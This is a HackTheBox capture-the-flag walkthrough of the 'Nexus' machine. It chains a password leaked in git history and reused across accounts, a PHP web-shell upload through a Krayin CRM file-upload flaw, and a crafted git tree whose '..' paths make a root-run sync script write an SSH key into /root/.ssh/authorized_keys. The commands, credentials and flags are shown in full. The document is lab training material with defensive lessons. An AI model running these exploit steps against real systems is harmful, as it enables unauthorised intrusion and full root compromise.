# HackTheBox — Nexus Walkthrough

## Machine Info
- IP: 10.129.70.159
- OS: Linux (Ubuntu 24.04.4 LTS, kernel 6.8.0-111-generic)
- Difficulty: Medium (chained credential-reuse + a bespoke path-traversal 0-day in a custom sync script)

## Summary
Nexus presents only SSH and HTTP. The HTTP vhost `nexus.htb` is a static corporate site whose careers page leaks a hiring manager's email. vhost fuzzing reveals two subdomains: a Gitea instance (`git.nexus.htb`) and a Krayin CRM instance (`billing.nexus.htb`). A public Gitea repo's git *history* leaks a database password that was later scrubbed from the live file — classic "secret committed then removed." That password, reused as a CRM login password, gets us into the Krayin CRM admin panel. From there, a very recent authenticated arbitrary-file-upload vulnerability in Krayin CRM (CVE-2026-38526, via the TinyMCE upload endpoint) gives code execution as `www-data`. Local enumeration turns up the *real* on-disk database password, which is reused a second time as the SSH password for the only human account, `jones` — netting `user.txt`. On the box, a custom systemd timer (`gitea-template-sync.timer`) runs a root-owned Python script every minute that syncs files out of any Gitea repository flagged as a "template," using unsanitized paths from `git ls-tree`. The script never blocks `..` path components, so a Gitea repo (reachable using jones' *third* instance of password reuse, this time on their Gitea account) can be crafted to write an SSH public key to `/root/.ssh/authorized_keys` — root in under a minute.

## Reconnaissance
```bash
export RHOST=10.129.70.159
nmap -p- --min-rate 2000 -T4 -oN scans/tcp-all.nmap $RHOST
nmap -p22,80 -sC -sV -oN scans/tcp-targeted.nmap $RHOST
```
Only two ports open:
- **22/tcp** — OpenSSH 9.6p1 (Ubuntu)
- **80/tcp** — nginx 1.24.0 (Ubuntu), redirects to `http://nexus.htb/`

With such a small surface, the web application (and any vhosts hiding behind it) is clearly the intended path.

## Enumeration

### The main site
`nexus.htb` is a static single-page corporate site for a fictional "Nexus Energy Authority." Nothing dynamic — no forms, no JS endpoints — but the careers section names a hiring manager, `j.matthew@nexus.htb`, and a general `careers@nexus.htb` alias. That name is worth keeping as a candidate username.

### vhost discovery
```bash
ffuf -u http://$RHOST/ -H "Host: FUZZ.nexus.htb" \
  -w /usr/share/dnsrecon/dnsrecon/data/subdomains-top1mil-5000.txt \
  -fs 154   # 154 bytes = the default-vhost redirect, filtered out as noise
```
This turns up two real subdomains:
- `git.nexus.htb` → Gitea 1.26.0 (200 OK)
- `billing.nexus.htb` → 302 redirect to `/admin/login` (Krayin CRM, confirmed by cookie names `krayin_crm_session` and the `Set-Cookie` structure)

### Gitea — a secret hiding in history, not in the file
Gitea's `/explore/repos` is browsable without auth and shows one public repo: `admin/krayin-docker-setup`. It contains a `.env` and `docker-compose.yml` describing exactly how Krayin CRM is deployed — and the `.env` currently sitting in the repo has a **blank** `DB_PASSWORD`. But this is a git repo, so history is fair game:

```bash
curl -H "Host: git.nexus.htb" \
  "http://$RHOST/admin/krayin-docker-setup/commit/1615c465b74e5d7ad3162873382dd8b3869ca892.diff"
```

The very first commit has `DB_PASSWORD=N27xh!!2ucY04` in plaintext. The *next* commit blanks it out — someone tried to scrub a secret after the fact, but git history doesn't forget. This is a textbook example of why deleting a line in a new commit does not remove a secret from a repository.

## Exploitation (Foothold)

### Step 1 — CRM login via the leaked password
The Krayin login form takes an email, not a username. Using the hiring manager's email found on the main site plus the git-leaked password:

```
email=j.matthew@nexus.htb
password=N27xh!!2ucY04
```

This succeeds — 302 redirect to `/admin/dashboard`. (This password turned out to be a *decoy* value relative to the real on-disk DB password found later, but it was still valid for the CRM login — a separate instance of password reuse.)

### Step 2 — Fingerprinting via a debug leak
`APP_DEBUG=true` in the Krayin `.env` means Laravel Debugbar renders on every page, including `/admin/login`. Its embedded JSON leaks the exact stack: **Laravel 12.54.1, PHP 8.3.6**, plus full server-side file paths (`/var/www/krayin/...`). That's enough to confirm this is a current Krayin CRM release and go looking for matching CVEs.

### Step 3 — CVE-2026-38526 (authenticated arbitrary file upload → RCE)
Research turned up **CVE-2026-38526**: Krayin CRM's `/admin/tinymce/upload` endpoint (used to let logged-in staff embed images in rich-text fields) does not validate the *content* of an uploaded file against its claimed type — a file can be sent with `Content-Type: image/jpeg` but a `.php` extension, and Krayin stores it verbatim under the public path `/storage/tinymce/<hash>.php`. Since that directory is web-accessible and PHP is configured to execute `.php` files there, this is a straight path to RCE for any authenticated user (CWE-434). I pulled the public PoC, read it in full before running anything, and reproduced its two HTTP calls manually with curl:

```bash
# Login (session + XSRF cookie), then:
curl --resolve billing.nexus.htb:80:$RHOST \
  -b cookies.txt -c cookies.txt -H "X-XSRF-TOKEN: $XSRF" \
  -F "file=@shell.php;type=image/jpeg;filename=shell.php" \
  "http://billing.nexus.htb/admin/tinymce/upload"
# → {"location":"http://billing.nexus.htb/storage/tinymce/<hash>.php"}

curl --resolve billing.nexus.htb:80:$RHOST \
  "http://billing.nexus.htb/storage/tinymce/<hash>.php?cmd=id"
# → uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

`curl --resolve` fakes the DNS resolution for the vhost without needing to touch `/etc/hosts`, which was convenient since I didn't have passwordless sudo in this environment.

## Privilege Escalation

### www-data → jones (user.txt)
With RCE as `www-data`, the real, un-scrubbed `.env` on disk is readable:

```
DB_PASSWORD=y27xb3ha!!74GbR
```

`/etc/passwd` shows only two human-relevant accounts: `git` and `jones` (uid 1000). The DB password is reused as `jones`' SSH password:

```bash
ssh jones@$RHOST   # password: y27xb3ha!!74GbR
```

`user.txt` (`/home/jones/user.txt`): `2f9c2239cfd9476ce193436dc5a54767`

### jones → root, via a custom root-owned sync script (root.txt)
Standard local enumeration (`sudo -l`, SUID, capabilities, cron) turned up nothing directly exploitable for jones — no sudo rights, only stock SUID binaries. But `/etc/gitea/` had one oddly-permissioned file: `template-sync.py`, world-readable while its sibling config files were not.

The script's job: for every Gitea repository flagged as a **template**, walk its tracked files (`git ls-tree -r HEAD`) and write each one into a staging directory:

```python
target = os.path.join(stage_path, filepath)   # filepath comes straight from git, unsanitized
os.makedirs(os.path.dirname(target), exist_ok=True)
with open(target, 'wb') as f:
    f.write(cat_result.stdout)
```

Two things made this dangerous:
1. `systemctl cat gitea-template-sync.service` shows `User=root`, and `gitea-template-sync.timer` fires it **every 60 seconds**.
2. `filepath` is never checked for `..` components — classic CWE-22 path traversal (the "Zip Slip" pattern, here via git tree paths instead of archive entries).

I verified locally, with plain `git` plumbing, that `git mktree` / `git ls-tree -r` happily accept and round-trip a literal `..` path component (an empty-name trick to force a *leading* slash was tried too, but git's own tree parser rejects that one — `..` traversal was the way in):

```bash
BLOB=$(printf '%s\n' "$(cat id_ed25519.pub)" | git hash-object -w --stdin)
T1=$(printf '100644 blob %s\tauthorized_keys\n' "$BLOB" | git mktree)
T2=$(printf '040000 tree %s\t.ssh\n' "$T1" | git mktree)
T3=$(printf '040000 tree %s\troot\n' "$T2" | git mktree)
T4=$(printf '040000 tree %s\t..\n' "$T3" | git mktree)
T5=$(printf '040000 tree %s\t..\n' "$T4" | git mktree)
T6=$(printf '040000 tree %s\t..\n' "$T5" | git mktree)
T7=$(printf '040000 tree %s\t..\n' "$T6" | git mktree)
TOP=$(printf '040000 tree %s\t..\n' "$T7" | git mktree)
git ls-tree -r "$TOP"
# 100644 blob <hash>  ../../../../../root/.ssh/authorized_keys
```
(Five `..` levels to climb out of `/home/git/template-staging/<owner>/<repo>/` back to filesystem root, then down into `root/.ssh/authorized_keys`.)

Gitea self-registration was disabled, but — third instance of password reuse on this box — `jones`' Krayin/system password also worked for their existing Gitea account. Using that account:

```bash
# Create a public repo already flagged as a template, via the Gitea API
curl -u "jones:y27xb3ha!!74GbR" -H "Host: git.nexus.htb" -H "Content-Type: application/json" \
  -d '{"name":"assets-template","auto_init":false,"template":true}' \
  "http://$RHOST/api/v1/user/repos"

# Push the crafted commit
git commit-tree $TOP -m "add authorized_keys template"   # → $COMMIT
git update-ref refs/heads/main $COMMIT
git remote add origin "http://jones:y27xb3ha!!74GbR@$RHOST/jones/assets-template.git"
git -c http.extraHeader="Host: git.nexus.htb" push origin refs/heads/main:refs/heads/main
```

Within a minute, `/var/log/template-sync.log` on the box showed:
```
Found 1 template repo(s)
Syncing template: jones/assets-template
  synced: ../../../../../root/.ssh/authorized_keys
```

```bash
ssh -i id_ed25519 root@$RHOST
# uid=0(root) gid=0(root) groups=0(root)
```

## Flags
- **user.txt:** `2f9c2239cfd9476ce193436dc5a54767` — obtained via SSH as `jones`, reached through git-history secret leak → CRM RCE (CVE-2026-38526) → on-disk `.env` password reuse.
- **root.txt:** `abed33d096a8eb63714d04e9879e4fe7` — obtained via a path-traversal arbitrary file write in a root-owned systemd timer (`gitea-template-sync.service`), abusing Gitea's "template repository" feature to smuggle a `../../../../../root/.ssh/authorized_keys` path past an unsanitized `os.path.join`.

## Lessons & Techniques
- **Git history is not a delete button.** Scrubbing a secret in a new commit does nothing to the object still reachable from an earlier commit — always audit full history (`git log -p`, or just walk `/commit/<hash>.diff` on an exposed Gitea/GitHub instance), not just the current tree.
- **Password reuse compounds.** This box reused one password lineage across three trust boundaries (DB → CRM login → SSH → Gitea account). Real-world equivalent: CWE-521/credential reuse across systems is one of the highest-value things to test for in any assessment once one credential is found.
- **`APP_DEBUG=true` in production-like environments is a fingerprinting and information-disclosure gift.** Treat any exposed Laravel Debugbar/Whoops page as a leak of framework version, file paths, and sometimes config values — narrow CVE research immediately.
- **Unrestricted file upload (CWE-434)** — validating `Content-Type` alone is not validating file type. CVE-2026-38526 is a fresh, real-world instance of this in Krayin CRM's TinyMCE upload handler.
- **Path traversal via non-filesystem input (CWE-22 / "Zip Slip" pattern) isn't limited to archive extraction.** Any code that reconstructs a filesystem path from attacker-influenced structured data — here, `git ls-tree` output — needs the same defense: reject `..` components and absolute paths, or resolve and validate against a known-safe base directory (`os.path.realpath` + prefix check) before ever calling `open()`/`makedirs()`.
- **Minimize what runs as root on a timer.** `gitea-template-sync.service` had no operational reason to run as `root` — it only ever needed write access to `/home/git/template-staging`. Running it as the `git` user (or a dedicated low-privilege service account) would have contained this bug to, at worst, overwriting Gitea's own data.
